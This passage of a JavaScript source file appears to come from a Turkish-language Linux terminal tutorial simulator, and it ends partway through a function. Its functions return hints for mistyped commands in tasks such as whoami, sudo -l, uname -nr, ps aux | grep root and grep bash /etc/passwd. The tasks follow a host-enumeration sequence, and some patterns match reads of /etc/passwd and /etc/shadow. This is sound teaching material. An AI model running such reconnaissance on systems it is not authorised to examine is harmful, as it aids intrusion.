(function () {
  const hasLine = (c, v) => c.out.split('\n').some(l => l.trim() === v);
  // whoami yerine yazılanlar için ipucu; me: o makinedeki kullanıcı
  const askedMe = (c, me) => (c.used('whoami', 'id', 'printenv', 'env') || /\$\{?(USER|LOGNAME)\b/.test(c.line)) && c.out.split('\n').some(l => l.trim() === me || l === 'USER=' + me || l.includes('(' + me + ') gid='));
  // Grup listesi beklenirken gelen yanlış cevaplar için ipucu
  const idHint = c => {
    const l = c.line.trim();
    if (c.shell.user === 'root') return 'Artık root shell\'indesin, root\'un gruplarını görürsün. Önce exit ile kendi kullanıcına dön.';
    if (/^sudo\s+(id|groups)\b/.test(l)) return 'sudo ile sorunca root\'un kimliği geldi. Kendi gruplarını görmek için sudo olmadan sor.';
    if (/^[iİıI][dD]$/.test(l) && l !== 'id') return 'Linux büyük ve küçük harfi ayırır. Komut küçük harfle id.';
    if (c.used('man') || /--help\b/.test(l)) return 'Yardımı açtın. Şimdi komutu seçeneksiz çalıştır, bütün bilgiyi tek satırda verir.';
    if (c.used('id') && c.err) return 'Seçenek ya da ad yazman gerekmez, yalnızca iki harfi yaz.';
    if (/^(id|groups)\s+[^-\s]/.test(l)) return 'Başka bir hesabın gruplarına baktın. Ad yazmazsan kendi grupların gelir.';
    if (c.flag('id', 'G')) return 'Yalnızca grup numaraları geldi. Adları da görmek için seçenekleri kaldır.';
    if (c.used('id')) return 'Seçenek çıktıyı tek bilgiye indirdi. Seçeneksiz çalıştırınca hepsi birlikte gelir.';
    if (c.used('whoami')) return 'Bu yalnızca adını verdi. Grupları da gösteren komutu dene.';
    if (c.arg('cat', '/etc/passwd')) return 'passwd yalnızca ana grubun numarasını tutar. Üyeliklerin için anlatımdaki komutu kullan.';
    if (/^(group|user|users)$/.test(l)) return 'Aradığın bu değil. Komut, İngilizce identity (kimlik) kelimesinin ilk iki harfi.';
    if (c.used('sudo')) return 'Bu, sudo ile çalıştırabildiklerini listeler. Ona birazdan geleceğiz, önce grupları bul.';
  };
  // Oturum listesi beklenirken gelen yanlış cevaplar için ipucu
  const whoHint = c => {
    const l = c.line.trim();
    if (/^who\s+(am\b|-m)/i.test(l)) return 'Bu yalnızca senin oturumunu gösterdi. Herkesi görmek için komutu tek başına yaz.';
    if (/^who$/i.test(l) && l !== 'who') return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^(woh|hwo|whos|whoo|wh)$/i.test(l)) return 'Çok yakın. İngilizce "kim" kelimesi: üç harf.';
    if (c.used('man') || /--help\b/.test(l)) return 'Yardımı açtın. Şimdi komutu seçeneksiz çalıştır, oturumları listelesin.';
    if (/^who\s+[^-\s|;]/.test(l)) return 'who yanına kullanıcı adı almaz. Tek başına çalıştır, listeden bak.';
    if (c.used('who') && c.err) return 'Seçenek gerekmez. Komutu tek başına çalıştır.';
    if (c.used('who')) return 'Bu çıktıda adres yok. Komutu seçeneksiz ve tek başına çalıştır.';
    if (c.used('whoami')) return 'Bu yalnızca seni gösterdi. Oturum açmış herkesi listeleyen daha kısa bir komut var.';
    if (c.used('id', 'groups')) return 'Bu bir hesabın numaralarını ve gruplarını verir, kimin bağlı olduğunu söylemez.';
    if (c.arg('cat', '/etc/passwd') || c.used('ls') && /\/home/.test(l)) return 'Burada bütün hesapları görürsün. Hesabı olan herkes şu an bağlı değildir.';
    if (/^(w|users|last|finger)\b/.test(l)) return 'Benzer iş yapan bir komut düşündün ama burada yok. Aradığın, whoami\'nin ilk üç harfi.';
    if (c.used('ps', 'ss', 'netstat')) return 'Bu süreçleri ya da ağ bağlantılarını listeler, onlara sonra geleceğiz. Şimdi oturum açan kullanıcıları iste.';
  };
  // sudo -l beklenirken gelen yanlış cevaplar için ipucu
  const sudolHint = c => {
    const l = c.line.trim();
    if (c.shell.user === 'root') return 'root shell açtın. exit ile çık, bu adımda yalnızca izinleri listelemen yeterli.';
    if (/^sudo\s*[–—−]/.test(l)) return 'Seçeneğin başında uzun çizgi var. Klavyedeki kısa tireyi kullan.';
    if (/^sudo-|^sudol\b/i.test(l)) return 'sudo ile seçeneğin arasına boşluk koy.';
    if (/^sudo\b/i.test(l) && !/^sudo\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^sudo\s+-\s+l/.test(l)) return 'Tire ile harf arasında boşluk olmaz.';
    if (/^sudo\s+l(ist)?$/.test(l)) return 'Tiresiz yazınca sudo bunu çalıştırılacak bir komut sandı. Seçenekler - ile başlar.';
    if (/^sudo\s+-(L|I|1|i1)$/.test(l)) return 'Seçenek, list kelimesinin küçük l harfi. 1 rakamına ve büyük I harfine benzer.';
    if (/^sudo\s+-list/.test(l)) return 'Uzun yazım iki tire ister. Tek tire ile yalnızca l yeterli.';
    if (/^sudo\s+-\S*l\s+\S/.test(l)) return 'Yalnızca tek bir komutun ya da başka bir hesabın iznini sordun. Bütün liste için yanına bir şey yazma.';
    if (c.used('man') || /--help\b|^sudo\s+-h$/.test(l)) return 'Listede "list user\'s privileges" yazan seçeneği bul.';
    if (l === 'sudo') return 'sudo tek başına yalnızca kullanımını yazar. Listelemek için bir seçenek gerekir.';
    if (/^(id|groups)\b/.test(l)) return 'Grupları gördün. Şimdi sudo\'nun kendisine sor.';
    if (/sudoers/.test(l)) return 'Kurallar gerçekten bu dosyada tutulur. Kendi izinlerini görmek için dosyayı açmadan sudo\'ya sorabilirsin.';
    if (/^su\b/.test(l)) return 'su başka bir kullanıcıya geçer. Burada geçiş yok, yalnızca izin listesi gerekiyor.';
    if (c.used('sudo') && c.err) return 'Bu seçenek listelemez. İngilizce "list" kelimesinin ilk harfini dene.';
    if (/^sudo\s+[^-]/.test(l)) return 'Bu komut root yetkisiyle çalıştı. Neleri çalıştırabildiğini görmek için sudo\'ya liste seçeneğini ver.';
  };
  // hostname beklenirken gelen yanlış cevaplar için ipucu
  const hostHint = c => {
    const l = c.line.trim();
    if (/^hostname$/i.test(l) && l !== 'hostname') return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^host\s+name|^host-name|^host_name/i.test(l)) return 'İki kelimeyi bitişik yaz.';
    if (c.used('man') || /--help\b|^hostname\s+-h$/.test(l)) return 'Komutu tanıdın. Şimdi seçeneksiz çalıştır, adı o yazsın.';
    if (/^(sudo\s+)?hostname\s+[^-\s|;]/.test(l)) return 'Yanına ad yazınca komut makinenin adını değiştirmeye çalışır. Öğrenmek için tek başına çalıştır.';
    if (c.arg('hostname', '-I') || c.arg('hostname', '-i')) return 'Bu, makinenin adresini verdi. Adı için komutu seçeneksiz çalıştır.';
    if (c.used('hostname')) return 'Seçenek gerekmez. Komutu tek başına çalıştır.';
    if (/^(host|name|hostnme|hostanme|hostnam|hostmane|hosname|hostnamectl|computername|hosts)\b/.test(l)) return 'Çok yakın. İki İngilizce kelime bitişik yazılır: host (makine) ve name (ad).';
    if (c.used('whoami', 'id', 'who')) return 'Bu kullanıcıları tanıtır. Burada makinenin adını arıyorsun.';
    if (c.used('uname')) return 'Bu çıktıda makinenin adı yok. Anlatımdaki komutu dene.';
    if (c.used('pwd')) return 'Bu, bulunduğun dizini gösterir. Burada makinenin adını arıyorsun.';
    if (c.used('echo')) return 'echo yazdığın metni geri verir, sisteme sormaz. Adı söyleyen komutu çalıştır.';
    if (c.used('sudo')) return 'Makinenin adını öğrenmek için root yetkisi gerekmez. Anlatımdaki komutu tek başına çalıştır.';
  };
  // uname beklenirken gelen yanlış cevaplar için ipucu; want: aranan bilginin --help satırı
  const unameHint = (c, want) => {
    const l = c.line.trim();
    if (/^uname\b/i.test(l) && !/^uname\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^uname\s*[–—−]/.test(l)) return 'Seçeneğin başında uzun çizgi var. Klavyedeki kısa tireyi kullan.';
    if (/^uname-/.test(l)) return 'uname ile seçeneğin arasına boşluk koy.';
    if (/^uname\s+-\s/.test(l)) return 'Tire ile harf arasında boşluk olmaz.';
    if (/^uname\s+\w/.test(l)) return 'Seçenekler - ile başlar.';
    if (/^(unmae|unam|uanme|unme|umame|uname-r)\b/.test(l)) return 'Çok yakın. Komutun yazımı: uname.';
    if (c.used('man') || /^uname\s.*--help\b/.test(l)) return 'Doğru yerdesin. "' + want + '" satırındaki seçeneği kullan.';
    if (/^uname\s+-h$/.test(l)) return 'uname -h\'yi tanımaz. Uzun yazımını dene: uname --help.';
    if (/^uname\s+-[A-Z]$/.test(l)) return 'Seçeneklerde de büyük ve küçük harf farklıdır.';
    if (c.used('uname') && c.err) return 'Böyle bir seçenek yok. Listeye bak: uname --help.';
    if (c.used('uname') && c.flag('uname', 'v') && /release/.test(want)) return '-v derleme bilgisini verir (version). Sana release gerekiyor.';
    if (/^uname$/.test(l)) return 'Seçeneksiz çalışınca yalnızca kernel\'ın adını yazar. uname --help listesine bak.';
    if (c.used('uname')) return 'Bu başka bir parçası. uname --help listesinde "' + want + '" satırını bul.';
    if (/os-release/.test(l)) return 'Bu dağıtımın adını ve sürümünü verir. Kernel\'ı uname anlatır.';
    if (/\/boot/.test(l)) return 'Burada kurulu kernel\'lar durur. Şu an çalışan başka olabilir, onu uname söyler.';
    if (c.used('hostname')) return 'Bu yalnızca makinenin adı. Kernel ve donanım için uname kullan.';
    if (/^(arch|lscpu|nproc|hostnamectl|lsb_release)\b/.test(l)) return 'Bu komut burada kurulu değil. Aynı bilgiyi uname verir.';
    if (c.used('echo')) return 'echo yazdığın metni geri verir, sisteme sormaz.';
  };
  // Bulunduğu dizini sorarken gelen yanlış cevaplar için ipucu
  const pwdHint = c => {
    const l = c.line.trim();
    if (/^pwd$/i.test(l) && l !== 'pwd') return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^(pdw|wpd|dwp|pwf|pwdd|pwd\?|p\s+wd|pw\s+d|cwd|p\.w\.d)(\s|$)/.test(l)) return 'Çok yakın. Baş harfleri sırayla yaz: print, working, directory.';
    if (c.used('man', 'type', 'which', 'whatis', 'help') || /--help\b/.test(l)) return 'Komutu tanıdın. Şimdi seçeneksiz çalıştır, yolu o yazsın.';
    if (c.used('pwd') && c.err) return 'Seçenek gerekmez. pwd\'yi tek başına çalıştır.';
    if (c.used('cd')) return 'cd seni başka bir dizine götürür, nerede olduğunu söylemez. Şu an ' + c.shell.cwd + ' dizinindesin.';
    if (c.used('ls')) return 'Bu, dizinin içindekileri listeler ama dizinin yolunu yazmaz.';
    if (c.used('whoami', 'id')) return 'Kullanıcıyı öğrendin, iyi bir ilk adım. Şimdi dizini sor.';
    if (c.used('hostname', 'uname')) return 'Bu makineyi tanıtır. Şimdi bulunduğun dizini sor.';
    if (c.used('exit')) return 'O shell kapandı. Yine de sor: şu an hangi dizindesin?';
    if (c.used('echo')) return 'echo yazdığın metni geri verir, sisteme sormaz.';
  };
  // nginx'i process listesinde ararken gelen yanlış cevaplar için ipucu
  const psHint = c => {
    const l = c.line.trim(), a = (c.ran.filter(x => x.name === 'ps').pop() || { args: [] }).args.join('');
    if (/^ps\b/i.test(l) && !/^ps\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^ps-?[aux]{2,}/.test(l)) return 'ps ile harflerin arasına boşluk koy.';
    if (/^(sp|psa|pss|p\s+s)\b/.test(l)) return 'Çok yakın. Komutun yazımı: ps.';
    if (c.used('man') || /--help\b/.test(l)) return 'Seçeneklere baktın. Şimdi a, u ve x harflerini birlikte kullan.';
    if (/grep\s+["']?[A-Z]/.test(l) && c.used('ps')) return 'grep de büyük ve küçük harfi ayırır. nginx\'i küçük harfle ara.';
    if (c.used('ps') && c.used('grep') && !c.out && /a/.test(a) && /x/.test(a)) return 'Liste tamdı ama grep bir şey bulamadı. Aradığın kelimenin yazımını kontrol et.';
    if (c.used('ps') && c.err) return 'ps bu harfi tanımadı. a, u ve x harflerini kullan.';
    if (c.used('ps') && c.out.includes('nginx')) return 'nginx çalışıyor ama kullanıcısı görünmüyor. u harfi o sütunu ekler.';
    if (c.used('ps') && /a/.test(a) && /x/.test(a)) return 'Liste tam ama nginx satırı ekranda yok. Süzdüğün kelimeyi değiştir.';
    if (c.used('ps') && /x/.test(a)) return 'Yalnızca kendi process\'lerini gördün. Başka kullanıcılarınki için a harfini ekle.';
    if (c.used('ps') && /[aeA]/.test(a)) return 'Burada yalnızca terminale bağlı olanlar var. nginx bir servis, x harfini de ekle.';
    if (c.used('ps')) return 'Bu yalnızca senin terminalin. Bütün sistemi görmek için üç harf ekle.';
    if (/^(systemctl|service)\b/.test(l)) return 'Bu komutu henüz görmedik. Çalışıp çalışmadığını process listesinden de anlarsın: ps.';
    if (/^(top|htop|pgrep|pidof|nginx)\b/.test(l)) return 'Bu burada yok. Anlatımdaki ps ile listele.';
    if (c.used('ss')) return 'ss portları gösterir, ona birazdan geleceğiz. Burada process listesine bak.';
    if (/^grep\b/.test(l)) return 'grep süzecek bir liste bekliyor. Önce process\'leri listele, sonra | ile grep\'e gönder.';
  };
  // Ortam değişkeni ararken gelen yanlış cevaplar için ipucu; name: aranan değişken
  const envHint = (c, name) => {
    const l = c.line.trim();
    if (/^(env|printenv)\b/i.test(l) && !/^(env|printenv)\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (new RegExp('^echo\\s+["\']?' + name + '\\b').test(l)) return 'Değişkenin değerini görmek için adının başına $ koy.';
    if (l.startsWith("echo '$")) return 'Tek tırnak içinde değişken açılmaz. Tırnağı kaldır.';
    if (/^\$\w+/.test(l)) return 'Shell değeri komut sanıp çalıştırmayı denedi. Başına echo koy.';
    if (/^(evn|nev|enviroment|environment|env\.|printev|set|vars?)\b/.test(l)) return 'Aradığın komut üç harfli: environment kelimesinin başı.';
    if (c.used('man') || /--help\b/.test(l)) return 'Komutu tanıdın. Şimdi seçeneksiz çalıştır.';
    if (c.used('env', 'printenv', 'export') && c.used('grep') && !c.out) return 'Süzünce hiçbir satır kalmadı. grep büyük ve küçük harfi ayırır, değişken adları büyük harfle yazılır.';
    if (c.used('env', 'printenv', 'export') && c.err) return 'Komutu tek başına çalıştır, bütün değişkenleri listeler.';
    if (c.used('env', 'printenv', 'export')) return 'Değişkenlere baktın ama aradığın satır bu çıktıda yok. Listenin tamamına bak.';
    if (c.used('echo')) return 'Bu başka bir değer. Önce env ile hepsini listele, sonra adları oku.';
    if (c.used('cat', 'ls')) return 'Ortam değişkenleri bir dosyada değil, process\'in kendisinde durur. Listeleyen komutu çalıştır.';
    if (c.used('sudo')) return 'Kendi ortamına bakmak için sudo gerekmez. Üstelik sudo ortamı temizler.';
    if (c.used('ps')) return 'Bu çalışan programları listeler. Değişkenler için env kullan.';
  };
  // /etc/passwd içinde bash hesaplarını süzerken gelen yanlış cevaplar için ipucu
  const passwdHint = c => {
    const l = c.line.trim();
    if (/shadow/.test(l)) return 'shadow parola özetlerini tutar, onu yalnızca yetkililer okuyabilir. Shell bilgisi passwd dosyasında.';
    if (/^passwd\b/.test(l)) return 'passwd komutu parola değiştirir. Sana gereken aynı adlı dosya: /etc/passwd.';
    if (/etc\/(password|paswd|passwrd|pass)\b/.test(l)) return 'Dosyanın adı kısa yazılır: /etc/passwd.';
    if (/(^|\s)(etc\/passwd|passwd)(\s|$)/.test(l) && c.err) return 'Dosya bu dizinde arandı. Tam yolunu yaz: /etc/passwd.';
    if (/^grep\s+\/etc\/passwd\s+\S*bash/.test(l)) return 'Sıra ters. Önce aradığın kelime, sonra dosyanın yolu.';
    if (/shells\b/.test(l)) return 'Bu dosya kurulu shell\'leri listeler. Hangi hesabın hangisini kullandığı /etc/passwd içinde.';
    if (c.used('grep') && /\bgrep\s+(-\w+\s+)*["']?[\w/]*B(ash|ASH)/.test(l) && !c.out) return 'grep büyük ve küçük harfi ayırır. bash\'i küçük harfle yaz.';
    if (c.arg('grep', '-c')) return 'Sayıyı buldun ama hesapların kendisi isteniyor. -c olmadan çalıştır.';
    if (c.arg('grep', '-v') && c.out.includes('nologin')) return '-v eşleşenleri gizler. Bash satırlarını görmek için onu kaldır.';
    if (c.out.includes('nologin')) return 'Servis hesapları da geldi. Yalnızca bash geçen satırları bırak.';
    if (c.used('who', 'whoami', 'id')) return 'Bu oturumla ilgili bilgi verir. Makinedeki bütün hesaplar /etc/passwd dosyasında.';
    if (/^grep\s+\S+$/.test(l)) return 'grep\'e nerede arayacağını da söyle: dosyanın yolunu ekle.';
    if (c.used('grep') && !c.out) return 'Hiçbir satır eşleşmedi. Aradığın kelimeyi ve dosyanın yolunu kontrol et.';
    if (c.used('grep') && c.shows(':x:')) return 'Bu yalnızca bazı hesaplar. Shell\'i bash olanların hepsi için bash kelimesini ara.';
  };
  // Diskleri listelerken gelen yanlış cevaplar için ipucu
  const lsblkHint = c => {
    const l = c.line.trim();
    if (/^lsblk\b/i.test(l) && !/^lsblk\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^ls\s+-?blk/.test(l)) return 'Boşluk koyunca ls komutu çalışır. İkisini bitişik yaz.';
    if (/^(lsbk|lslbk|lsblock|lsbkl|lblk|slblk|lsdisk|lsdsk|blk)\b/.test(l)) return 'Çok yakın. Komutun yazımı: ls ve blk, bitişik.';
    if (c.used('man') || /--help\b/.test(l)) return 'Komutu tanıdın. Şimdi seçeneksiz çalıştır.';
    if (/^(sudo\s+)?(df|fdisk|mount|parted|blkid|du)\b/.test(l)) return 'Gerçek sistemde bu da disk bilgisi verir ama burada kurulu değil. Anlatımdaki komutu kullan.';
    if (c.used('lsusb', 'lspci', 'lsof')) return 'Aynı aileden ama başka bir şeyi listeliyor. Diskler için blk ile biteni çalıştır.';
    if (c.used('lsblk')) return 'Listenin tamamına bak, / işareti MOUNTPOINTS sütununda.';
    if (c.used('ls')) return 'ls dizinin içindekileri gösterir, hangi diskte durduğunu söylemez.';
  };
  // Yalnızca PATH istenirken gelen yanlış cevaplar için ipucu
  const pathHint = c => {
    const l = c.line.trim();
    if (/^env\s+["']?\$?PATH/.test(l)) return 'env\'den sonra yazılan kelime komut sayılır. Listeyi | ile grep\'e gönder veya printenv PATH yaz.';
    if (/^printenv\s+\$PATH/.test(l)) return 'printenv değişkenin adını ister, $ koyma.';
    if (/\$path\b|^printenv\s+path\b/i.test(l) && !/PATH/.test(l)) return 'Değişken adları büyük küçük harfe duyarlıdır. PATH\'i büyük harfle yaz.';
    if (/^(which|whereis|type)\b/.test(l)) return 'Bu tek bir komutun yerini bulur. Aranan dizinlerin listesi PATH değişkeninde.';
    if (/^grep\b/.test(l)) return 'grep süzecek bir liste bekliyor. Önce env, sonra | ile grep.';
    if (c.used('env', 'printenv', 'export') && c.out.includes('/usr/local/bin') && c.out.trim().split('\n').length > 1) return 'PATH listede ama diğerleri de var. Çıktıyı grep ile süz.';
    return envHint(c, 'PATH');
  };
  // Yalnızca root process'leri istenirken gelen yanlış cevaplar için ipucu
  const rootHint = c => {
    const l = c.line.trim(), a = (c.ran.filter(x => x.name === 'ps').pop() || { args: [] }).args.join('');
    if (/^ps\b/i.test(l) && !/^ps\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^ps-?[aux]{2,}/.test(l)) return 'ps ile harflerin arasına boşluk koy.';
    if (/^ps\s[^|]*\bgrep\b/.test(l)) return 'ps ile grep\'in arasına | koy. Yoksa ps hepsini kendi seçeneği sanır.';
    if (/^ps\s.*>/.test(l)) return '> çıktıyı dosyaya yazar. Başka bir komuta göndermek için | kullan.';
    if (/^(top|htop|pgrep)\b/.test(l)) return 'Bu burada yok. ps ile listele, grep ile süz.';
    if (/^grep\b/.test(l)) return 'grep süzecek bir liste bekliyor. Önce process\'leri listele, sonra | ile grep\'e gönder.';
    if (c.used('man') || /--help\b/.test(l)) return 'Seçeneklere baktın. Şimdi listeyi al ve süz.';
    if (c.used('ps') && c.err) return 'Komutun bir parçası tanınmadı. ps aux ile listele, sonra | grep ile süz.';
    if (c.used('ps') && c.used('grep') && !c.out && /ROOT|Root/.test(l)) return 'grep büyük ve küçük harfi ayırır. root\'u küçük harfle ara.';
    if (/grep\s+(-\w*v)/.test(l) && c.out && !/^root\s/m.test(c.out)) return '-v eşleşenleri gizler. root satırlarını görmek için onu kaldır.';
    if (c.used('ps') && !(/a/.test(a) && /x/.test(a)) && !/[eA]/.test(a)) return 'Bu listede servisler yok. Önce bütün process\'leri al.';
    if (c.used('ps') && c.out.includes('sshd') && !/^root\s/m.test(c.out)) return 'Bu listede kullanıcı sütunu yok, root\'u süzemezsin. ps aux kullan.';
    if (c.used('ps') && c.out.includes('sshd') && c.out.includes('cron')) return 'Liste tam ama root olmayan satırlar da var. grep ile süz.';
    if (c.used('ps') && c.out) return 'Bu yalnızca bazı process\'ler. root\'un hepsi için root kelimesini ara.';
    if (c.used('ps')) return 'Süzünce hiçbir satır kalmadı. Tam listede root kelimesini ara.';
    if (c.used('sudo', 'su')) return 'Listeyi görmek için root olman gerekmez.';
  };
  // Kullanıcı adı beklenirken gelen yanlış cevaplar için ipucu
  const whoamiHint = c => {
    const l = c.line.trim();
    if (c.shell.user === 'root') return 'Artık root shell\'indesin, cevap da root olur. Önce exit ile kendi kullanıcına dön.';
    if (/^sudo\b/.test(l)) return 'sudo komutu başka bir kullanıcı olarak, çoğunlukla root olarak çalıştırır. Kendini öğrenmek için sudo olmadan sor.';
    if (/^who\s+a/i.test(l)) return 'Boşluk koyunca shell whoami değil who komutunu çalıştırır. Üç kelimeyi bitişik yaz.';
    if (/^whoami$/i.test(l) && l !== 'whoami') return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (/^(whoiam|whoim|whoam|whami|whoamı|woami|whoami\?|who-am-i|who_am_i)$/i.test(l)) return 'Çok yakın. Kelimelerin sırası: who, am, i. Boşluk ve işaret koyma.';
    if (c.used('who')) return 'who oturum açmış kullanıcıları listeler. Senin kim olduğunu tek kelimeyle söyleyen başka bir komut var.';
    if (c.used('man', 'type', 'which', 'whatis') || /--help\b/.test(l)) return 'Komutu tanıdın. Şimdi seçeneksiz çalıştır, cevabı o versin.';
    if (/^whoami\s+\S/.test(l)) return 'whoami\'nin yanına bir şey yazman gerekmez, tek başına çalıştır.';
    if (/^echo\b/.test(l)) return 'echo yalnızca yazdığını geri verir. Cevabı sisteme sorman gerekiyor.';
    if (c.used('id')) return 'Bu yalnızca numarayı ya da grupları verdi. Kullanıcı adını yazan komutu çalıştır.';
    if (c.used('hostname', 'uname')) return 'Bu makineyi tanıtır. Burada kullanıcıyı arıyorsun.';
  };
  // /var/www/html içinden göreli yolla /var/log'a giderken gelen yanlış cevaplar için ipucu
  const relupHint = c => {
    const l = c.line.trim(), a = (c.ran.filter(x => x.name === 'cd').pop() || { args: [] }).args[0] || '', back = 'cd /var/www/html ile geri dön, ';
    if (c.shell.cwd === '/var/log') return 'Doğru yerdesin ama göreli yol kullanmadın. ' + back + 'bu kez .. ile başla.';
    if (/^cd\.\./.test(l)) return 'cd ile iki noktanın arasına boşluk koy.';
    if (/^cd\s+(\.\.\s+)+\S/.test(l)) return 'Basamakların arasına boşluk değil / koy.';
    if (/^cd\s+\.{3,}/.test(l)) return 'Üç ya da dört nokta olmaz. Her basamak için ayrı .. yaz, aralarına / koy.';
    if (a === '../log') return 'Bir basamak çıkınca /var/www dizinindesin, log orada değil. Bir .. daha ekle.';
    if (/^(\.\/)?log\/?$/.test(a) && c.err) return 'log bulunduğun dizinin içinde değil. Önce .. ile yukarı çık.';
    if (/^(\.\.\/){3,}log/.test(a) && c.err) return 'Fazla çıktın: üç basamak yukarısı kök dizin. İki tane .. yeter.';
    if (c.used('cd') && !c.err && c.shell.cwd !== '/var/www/html') return `Şu an ${c.shell.cwd} dizinindesin. Buradan göreli yolla devam et veya cd /var/www/html ile baştan başla.`;
    return cdHint(c);
  };
  // Makine adı ve kernel release'i birlikte istenirken gelen yanlış cevaplar için ipucu
  const firstlookHint = c => {
    const l = c.line.trim();
    if (/^uname\b/i.test(l) && !/^uname\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
    if (c.used('man') || /--help\b/.test(l)) return 'Listede "network node hostname" ve "kernel release" satırlarının harflerini bul, birlikte yaz.';
    if (c.used('uname') && c.err) return 'uname bu seçeneği tanımadı. Tek tirenin arkasına n ve r harflerini yaz.';
    if (c.shows('5.4.0-42-generic')) return 'Release geldi, makinenin adı eksik. Bir seçenek daha ekle.';
    if (c.shows('depo-02') && c.used('uname', 'hostname', 'cat')) return 'Makinenin adı geldi, kernel release eksik. uname ikisini birlikte verebilir.';
    if (/^uname\s+-\w*v/.test(l)) return 'v derleme bilgisini verir. Release için küçük r harfi.';
    if (c.used('uname')) return 'Bu iki bilgi çıktıda yok. Ad için n, release için r harfini kullan.';
    if (/os-release/.test(l)) return 'Bu dosya distro\'yu anlatır. Kernel release\'i uname verir.';
  };
  // Oturumu açık diğer kullanıcının passwd satırı istenirken gelen yanlış cevaplar için ipucu
  const otheruserHint = c => {
    const l = c.line.trim();
    if (/shadow/.test(l)) return 'shadow parola özetlerini tutar. Hesap satırı /etc/passwd dosyasında.';
    if (/^who\s+am\b|^whoami\b/.test(l)) return 'Bu yalnızca seni gösterdi. Herkesi görmek için who yaz.';
    if (c.used('who') && c.shows('ayse')) return 'Adı buldun: ayse. Şimdi bu adı /etc/passwd içinde grep ile ara.';
    if (c.used('id')) return 'id numaraları ve grupları verir, shell\'i yazmaz. Hesap satırını /etc/passwd içinde ara.';
    if (/^grep\s+\S+$/.test(l)) return 'grep\'e nerede arayacağını da söyle: /etc/passwd.';
    if (/^grep\s+\/etc\/passwd\s/.test(l)) return 'Sıra ters. Önce aradığın ad, sonra dosyanın yolu.';
    if (c.used('grep') && c.err) return 'Dosyanın tam yolunu yaz: /etc/passwd.';
    if (c.out.includes('ayse:x:')) return 'Başka hesaplar da geldi. Yalnızca oturumu açık olan kullanıcının adını ara.';
    if (/passwd/.test(l) && c.used('grep') && c.out) return 'Bu başka bir hesap. Şu an kimin bağlı olduğunu who ile öğren.';
    if (c.used('grep') && !c.out) return 'Hiçbir satır eşleşmedi. Adı who çıktısındaki gibi, küçük harfle yaz.';
    if (c.used('ps')) return 'Process\'lerden de ipucu çıkar ama oturumları doğrudan who listeler.';
  };
  // cd görevlerinde yapılan hataya göre ipucu
  const cdHint = c => {
    const line = c.line.trim(), ran = c.ran.filter(x => x.name === 'cd').pop(), a = ran && ran.args[0];
    if (/^cd[/.~]/.test(line)) return 'cd ile yolun arasına boşluk koy.';
    if (/^CD\b/i.test(line) && !/^cd\b/.test(line)) return 'Linux büyük ve küçük harfi ayırır. Komutun adı küçük harfle cd.';
    if (/^[/~]\S*$/.test(line)) return 'Yalnızca yolu yazdın. O dizine geçmek için başına cd koy.';
    if (!ran) return;
    if (ran.err.includes('Permission denied')) return 'Bu dizine girme yetkin yok.';
    if (ran.err.includes('Not a directory')) return 'Bu bir dizin değil. cd yalnızca dizine geçer.';
    if (ran.err.includes('No such file')) return /[A-Z]/.test(a) ? 'Linux büyük ve küçük harfi ayırır. Yolu küçük harfle dene.' :
      a[0] === '/' ? `${a} diye bir dizin yok. Yazımı kontrol et.` : `"${a}" / ile başlamadığı için ${c.shell.cwd} içinde arandı. Tam yol için başına / koy.`;
    return `Şu an ${c.shell.cwd} dizinindesin.`;
  };
  // Home dizinine dönerken yapılan hataya göre ipucu
  const homeHint = c => {
    const l = c.line.trim();
    if (/^cd\s+["']~/.test(l)) return 'Tırnak içindeki ~ genişletilmez. Tırnakları kaldır.';
    if (/^cd\s+\/?home\/?$/.test(l)) return 'Seninki /home dizininin altında: /home/ogrenci. Ama bunu yazmadan da dönebilirsin.';
    if (/^cd\s+ogrenci\/?$/.test(l)) return `Bu ad ${c.shell.cwd} içinde arandı. Home dizinine dönmek için ad yazman gerekmez.`;
    if (/^~\/?$/.test(l)) return 'Yalnızca yolu yazdın. O dizine geçmek için başına cd koy.';
    if (/^pwd$/.test(l)) return 'pwd yalnızca nerede olduğunu yazar. Dizin değiştirmek için cd kullan.';
    if (/^cd\s+\.\./.test(l)) return `Üst dizine çıktın, şu an ${c.shell.cwd} dizinindesin. Home dizinine tek adımda dönebilirsin.`;
    return cdHint(c);
  };
  // Tek dosyayı sudo ile okurken yapılan hataya göre ipucu
  const sudoHint = c => {
    const l = c.line.trim();
    if (c.shell.user === 'root') return 'root shell açtın. exit ile çık ve aynı işi tek komutla yap.';
    if (/^sudo\s+cd\b/.test(l)) return 'cd ayrı bir program değil, sudo onu çalıştıramaz. Dizine girmen gerekmez, cat dosyanın yolunu alır.';
    if (/^cd\b/.test(l)) return 'Dizine girmen gerekmez. cat dosyanın tam yolunu alır.';
    if (/^(sudo\s+)?\/root\/not\.txt$/.test(l)) return 'Bu bir metin dosyası, program değil. Okumak için yolun önüne cat koy.';
    if (/^sudo\w+/.test(l)) return 'sudo ile komutun arasına boşluk koy.';
    if (/^cat\s+sudo\b/.test(l)) return 'Sıra ters: sudo en başa gelir, ardından çalıştıracağı komut.';
    if (/^su\b/.test(l)) return 'su root\'un parolasını ister. sudo senin yetkinle çalışır.';
    if (/^sudo\s+ls\b/.test(l) && !c.err) return 'Dosyanın adını gördün. İçini okuyan komut cat.';
    if (c.err.includes('Simülasyon') && /not\.txt/.test(l)) return 'Bu komut simülasyonda yok. Dosyayı cat ile oku.';
    if (c.err.includes('Permission denied')) return 'Yetkin yetmedi. Aynı komutu root olarak çalıştır.';
